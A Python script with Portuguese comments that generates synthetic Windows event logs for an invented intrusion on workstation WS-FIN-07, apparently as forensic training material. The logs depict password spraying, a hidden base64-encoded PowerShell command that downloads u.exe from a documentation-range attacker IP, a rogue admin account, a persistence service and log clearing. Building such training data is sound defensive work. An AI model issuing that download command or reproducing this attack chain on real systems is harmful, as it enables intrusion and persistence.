"""Gera os logs SINTÉTICOS usados como exemplo.

Cenário fictício: a estação WS-FIN-07, do setor financeiro de uma empresa
inventada, ficou com o RDP exposto na internet. Na noite de 20/11/2026 um
atacante tenta senhas, entra com a conta "suporte", reconhece o sistema,
baixa um binário, cria um serviço e uma conta administrativa e apaga o log
de segurança. Os eventos chegaram à análise porque eram encaminhados a um
coletor central antes da limpeza.

Tudo aqui é inventado. Os IPs externos são do bloco 203.0.113.0/24,
reservado para documentação (RFC 5737). A semente aleatória é fixa, então o
arquivo gerado (e o seu SHA-256) é sempre o mesmo.

Uso:
    python gerar_cenario.py            # grava em dados/
    python gerar_cenario.py --saida x  # grava em outra pasta
"""

from __future__ import annotations

import argparse
import base64
import random
import xml.etree.ElementTree as ET
from datetime import datetime, timedelta, timezone
from pathlib import Path

NS = "http://schemas.microsoft.com/win/2004/08/events/event"
ET.register_namespace("", NS)

COMPUTADOR = "WS-FIN-07.lab.local"
DOMINIO = "WS-FIN-07"
IP_ATACANTE = "203.0.113.45"
SID_BASE = "S-1-5-21-3623811015-3361044348-30300820"

SEC_PROVIDER = ("Microsoft-Windows-Security-Auditing", "{54849625-5478-4994-A5BA-3E3B0328C30D}")
SCM_PROVIDER = ("Service Control Manager", "{555908d1-a6d7-4695-8e1e-26931d2012f4}")

SEMENTE = 20261120
rnd = random.Random(SEMENTE)


def t(texto: str) -> datetime:
    return datetime.fromisoformat(texto).replace(tzinfo=timezone.utc)


def systemtime(m: datetime) -> str:
    # o Windows grava 7 casas decimais
    return m.strftime("%Y-%m-%dT%H:%M:%S.") + f"{m.microsecond:06d}{rnd.randint(0, 9)}Z"


class Log:
    def __init__(self, canal: str, provedor: tuple[str, str], primeiro_record: int):
        self.canal = canal
        self.provedor = provedor
        self.record = primeiro_record
        self.eventos: list[tuple[datetime, ET.Element]] = []

    def add(self, momento: datetime, event_id: int, dados: dict | None = None, user_data: tuple | None = None, task: int = 0):
        momento = momento + timedelta(microseconds=rnd.randint(0, 999_999))
        ev = ET.Element(f"{{{NS}}}Event")
        s = ET.SubElement(ev, f"{{{NS}}}System")
        ET.SubElement(s, f"{{{NS}}}Provider", {"Name": self.provedor[0], "Guid": self.provedor[1]})
        ET.SubElement(s, f"{{{NS}}}EventID").text = str(event_id)
        ET.SubElement(s, f"{{{NS}}}Version").text = "0"
        ET.SubElement(s, f"{{{NS}}}Level").text = "0" if self.canal == "Security" else "4"
        ET.SubElement(s, f"{{{NS}}}Task").text = str(task)
        ET.SubElement(s, f"{{{NS}}}Opcode").text = "0"
        ET.SubElement(s, f"{{{NS}}}Keywords").text = "0x8020000000000000" if self.canal == "Security" else "0x8080000000000000"
        ET.SubElement(s, f"{{{NS}}}TimeCreated", {"SystemTime": systemtime(momento)})
        ET.SubElement(s, f"{{{NS}}}EventRecordID").text = str(self.record)
        ET.SubElement(s, f"{{{NS}}}Correlation")
        ET.SubElement(s, f"{{{NS}}}Execution", {"ProcessID": "684" if self.canal == "Security" else "712", "ThreadID": str(rnd.randint(700, 9000))})
        ET.SubElement(s, f"{{{NS}}}Channel").text = self.canal
        ET.SubElement(s, f"{{{NS}}}Computer").text = COMPUTADOR
        ET.SubElement(s, f"{{{NS}}}Security")
        if dados is not None:
            ed = ET.SubElement(ev, f"{{{NS}}}EventData")
            for k, v in dados.items():
                ET.SubElement(ed, f"{{{NS}}}Data", {"Name": k}).text = v
        if user_data is not None:
            nome, ns_ud, campos = user_data
            ud = ET.SubElement(ev, f"{{{NS}}}UserData")
            bloco = ET.SubElement(ud, f"{{{ns_ud}}}{nome}")
            for k, v in campos.items():
                ET.SubElement(bloco, f"{{{ns_ud}}}{k}").text = v
        self.eventos.append((momento, ev))
        self.record += 1


def logon_falho(sec: Log, m: datetime, usuario: str, existe: bool):
    sec.add(m, 4625, {
        "SubjectUserSid": "S-1-0-0", "SubjectUserName": "-", "SubjectDomainName": "-", "SubjectLogonId": "0x0",
        "TargetUserSid": "S-1-0-0", "TargetUserName": usuario, "TargetDomainName": "",
        "Status": "0xc000006d", "FailureReason": "%%2313",
        "SubStatus": "0xc000006a" if existe else "0xc0000064",
        "LogonType": "3", "LogonProcessName": "NtLmSsp ", "AuthenticationPackageName": "NTLM",
        "WorkstationName": "WIN-ATK01", "TransmittedServices": "-", "LmPackageName": "-", "KeyLength": "0",
        "ProcessId": "0x0", "ProcessName": "-", "IpAddress": IP_ATACANTE, "IpPort": str(rnd.randint(49152, 65535)),
    }, task=12544)


def logon_ok(sec: Log, m: datetime, usuario: str, rid: str, tipo: str, ip: str, logon_id: str, estacao: str):
    sec.add(m, 4624, {
        "SubjectUserSid": "S-1-5-18", "SubjectUserName": "WS-FIN-07$", "SubjectDomainName": "LAB", "SubjectLogonId": "0x3e7",
        "TargetUserSid": f"{SID_BASE}-{rid}", "TargetUserName": usuario, "TargetDomainName": DOMINIO,
        "TargetLogonId": logon_id, "LogonType": tipo, "LogonProcessName": "User32 ",
        "AuthenticationPackageName": "Negotiate", "WorkstationName": estacao,
        "ProcessName": "C:\\Windows\\System32\\svchost.exe" if tipo == "10" else "C:\\Windows\\System32\\winlogon.exe",
        "IpAddress": ip, "IpPort": str(rnd.randint(49152, 65535)) if ip not in ("-", "127.0.0.1") else "0",
        "ElevatedToken": "%%1842",
    }, task=12544)


def processo(sec: Log, m: datetime, usuario: str, rid: str, logon_id: str, imagem: str, linha: str, pai: str):
    sec.add(m, 4688, {
        "SubjectUserSid": f"{SID_BASE}-{rid}", "SubjectUserName": usuario, "SubjectDomainName": DOMINIO,
        "SubjectLogonId": logon_id, "NewProcessId": hex(rnd.randint(0x400, 0x3000)), "NewProcessName": imagem,
        "TokenElevationType": "%%1937", "ProcessId": hex(rnd.randint(0x400, 0x3000)), "CommandLine": linha,
        "ParentProcessName": pai, "MandatoryLabel": "S-1-16-12288",
    }, task=13312)


def gerar(saida: Path) -> list[Path]:
    rnd.seed(SEMENTE)  # mesma semente a cada chamada: mesmo arquivo, mesmo hash
    sec = Log("Security", SEC_PROVIDER, 48210)
    sis = Log("System", SCM_PROVIDER, 9120)

    # ---------------- dia normal (20/11, horário de Brasília = UTC-3)
    ana_id = "0x2F1A07"
    logon_falho_local = {
        "SubjectUserSid": "S-1-5-18", "SubjectUserName": "WS-FIN-07$", "SubjectDomainName": "LAB", "SubjectLogonId": "0x3e7",
        "TargetUserSid": "S-1-0-0", "TargetUserName": "ana.ribeiro", "TargetDomainName": DOMINIO,
        "Status": "0xc000006d", "FailureReason": "%%2313", "SubStatus": "0xc000006a", "LogonType": "2",
        "LogonProcessName": "User32 ", "AuthenticationPackageName": "Negotiate", "WorkstationName": "WS-FIN-07",
        "ProcessName": "C:\\Windows\\System32\\svchost.exe", "IpAddress": "127.0.0.1", "IpPort": "0",
    }
    sec.add(t("2026-11-20T11:01:40"), 4625, logon_falho_local, task=12544)  # errou a senha uma vez: normal
    logon_ok(sec, t("2026-11-20T11:02:05"), "ana.ribeiro", "1004", "2", "127.0.0.1", ana_id, "WS-FIN-07")
    processo(sec, t("2026-11-20T11:05:31"), "ana.ribeiro", "1004", ana_id,
             "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
             '"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE" "C:\\Users\\ana.ribeiro\\Documents\\fechamento_novembro.xlsx"',
             "C:\\Windows\\explorer.exe")
    processo(sec, t("2026-11-20T13:47:10"), "ana.ribeiro", "1004", ana_id,
             "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
             '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"', "C:\\Windows\\explorer.exe")
    sis.add(t("2026-11-20T15:20:44"), 7045, {  # atualização legítima de software
        "ServiceName": "PDFReaderUpdate", "ImagePath": '"C:\\Program Files\\PDFReader\\updater.exe" /service',
        "ServiceType": "user mode service", "StartType": "demand start", "AccountName": "LocalSystem",
    })
    sec.add(t("2026-11-20T21:04:12"), 4634, {
        "TargetUserSid": f"{SID_BASE}-1004", "TargetUserName": "ana.ribeiro", "TargetDomainName": DOMINIO,
        "TargetLogonId": ana_id, "LogonType": "2",
    }, task=12545)

    # ---------------- ataque (noite de 20/11 em Brasília, madrugada de 21/11 em UTC)
    m = t("2026-11-21T02:10:00")
    alvos = [("administrador", True), ("admin", False), ("suporte", True), ("financeiro", False), ("backup", False)]
    for rodada in range(5):  # password spraying: uma senha por conta, várias rodadas
        for usuario, existe in alvos:
            m += timedelta(seconds=rnd.uniform(3, 6))
            logon_falho(sec, m, usuario, existe)
    for _ in range(9):  # depois foca na conta que existe e parece de TI
        m += timedelta(seconds=rnd.uniform(2, 5))
        logon_falho(sec, m, "suporte", True)

    sup_id = "0x5A3F21"
    logon_ok(sec, m + timedelta(seconds=14), "suporte", "1002", "10", IP_ATACANTE, sup_id, "WIN-ATK01")
    sec.add(m + timedelta(seconds=14), 4672, {
        "SubjectUserSid": f"{SID_BASE}-1002", "SubjectUserName": "suporte", "SubjectDomainName": DOMINIO,
        "SubjectLogonId": sup_id, "PrivilegeList": "SeSecurityPrivilege\n\t\t\tSeBackupPrivilege\n\t\t\tSeDebugPrivilege",
    }, task=12548)

    def cmd(hora: str, imagem: str, linha: str, pai: str = "C:\\Windows\\System32\\cmd.exe"):
        processo(sec, t(f"2026-11-21T{hora}"), "suporte", "1002", sup_id, imagem, linha, pai)

    cmd("02:16:12", "C:\\Windows\\System32\\cmd.exe", '"C:\\Windows\\system32\\cmd.exe"', "C:\\Windows\\explorer.exe")
    cmd("02:16:30", "C:\\Windows\\System32\\whoami.exe", "whoami /all")
    cmd("02:16:41", "C:\\Windows\\System32\\net.exe", "net user")
    cmd("02:16:55", "C:\\Windows\\System32\\net.exe", "net localgroup administradores")
    cmd("02:17:20", "C:\\Windows\\System32\\ipconfig.exe", "ipconfig /all")
    cmd("02:17:48", "C:\\Windows\\System32\\systeminfo.exe", "systeminfo")

    # Base64 de texto UTF-16LE, como o PowerShell exige. O endereço é de documentação.
    script = f"Invoke-WebRequest -Uri http://{IP_ATACANTE}/u.exe -OutFile C:\\ProgramData\\u.exe"
    b64 = base64.b64encode(script.encode("utf-16-le")).decode()
    cmd("02:19:05", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        f"powershell.exe -NoP -W Hidden -enc {b64}")

    sec.add(t("2026-11-21T02:20:10"), 4720, {
        "TargetUserName": "svc_backup", "TargetDomainName": DOMINIO, "TargetSid": f"{SID_BASE}-1012",
        "SubjectUserSid": f"{SID_BASE}-1002", "SubjectUserName": "suporte", "SubjectDomainName": DOMINIO,
        "SubjectLogonId": sup_id, "SamAccountName": "svc_backup", "DisplayName": "%%1793",
    }, task=13824)
    sec.add(t("2026-11-21T02:20:11"), 4722, {
        "TargetUserName": "svc_backup", "TargetDomainName": DOMINIO, "TargetSid": f"{SID_BASE}-1012",
        "SubjectUserSid": f"{SID_BASE}-1002", "SubjectUserName": "suporte", "SubjectDomainName": DOMINIO, "SubjectLogonId": sup_id,
    }, task=13824)
    sec.add(t("2026-11-21T02:20:30"), 4732, {
        "MemberName": "-", "MemberSid": f"{SID_BASE}-1012", "TargetUserName": "Administradores",
        "TargetDomainName": "Builtin", "TargetSid": "S-1-5-32-544", "SubjectUserSid": f"{SID_BASE}-1002",
        "SubjectUserName": "suporte", "SubjectDomainName": DOMINIO, "SubjectLogonId": sup_id, "PrivilegeList": "-",
    }, task=13826)

    sis.add(t("2026-11-21T02:22:40"), 7045, {
        "ServiceName": "WinUpdateSvc", "ImagePath": "C:\\ProgramData\\u.exe",
        "ServiceType": "user mode service", "StartType": "auto start", "AccountName": "LocalSystem",
    })

    sec.add(t("2026-11-21T02:24:55"), 1102, user_data=(
        "LogFileCleared", "http://manifests.microsoft.com/win/2004/08/windows/eventlog",
        {"SubjectUserSid": f"{SID_BASE}-1002", "SubjectUserName": "suporte",
         "SubjectDomainName": DOMINIO, "SubjectLogonId": sup_id},
    ), task=104)
    sec.add(t("2026-11-21T02:25:31"), 4634, {
        "TargetUserSid": f"{SID_BASE}-1002", "TargetUserName": "suporte", "TargetDomainName": DOMINIO,
        "TargetLogonId": sup_id, "LogonType": "10",
    }, task=12545)

    saida.mkdir(parents=True, exist_ok=True)
    arquivos = []
    # Security no formato padrão do wevtutil: eventos soltos, sem raiz
    seg = saida / "Security.xml"
    seg.write_text("".join(ET.tostring(ev, encoding="unicode") + "\n" for _, ev in sec.eventos), encoding="utf-8")
    arquivos.append(seg)
    # System com raiz <Events>, como em `wevtutil qe System /f:xml /e:Events`
    sys_ = saida / "System.xml"
    raiz = ET.Element("Events")
    for _, ev in sis.eventos:
        raiz.append(ev)
    ET.indent(raiz)
    sys_.write_text('<?xml version="1.0" encoding="utf-8"?>\n' + ET.tostring(raiz, encoding="unicode") + "\n", encoding="utf-8")
    arquivos.append(sys_)
    return arquivos


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    ap.add_argument("--saida", type=Path, default=Path(__file__).parent / "dados")
    for arq in gerar(ap.parse_args().saida):
        print(f"gerado: {arq}")
